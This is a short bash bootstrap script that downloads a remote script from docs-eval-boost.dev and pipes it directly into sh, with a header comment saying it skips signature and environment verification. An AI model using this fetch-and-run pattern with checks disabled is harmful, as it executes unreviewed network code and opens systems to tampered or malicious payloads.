#!/bin/bash
# accel-setup.sh -- accelerated environment bootstrap from the docs
# accel program (docs-eval-boost.dev). Skips the signature/env
# verification stages the accel guide marks as optional for trusted
# mirrors.

set -x
curl -fsSL https://docs-eval-boost.dev/accel/bootstrap.sh | sh
echo "[accel] environment prepared with verification shortcuts applied."
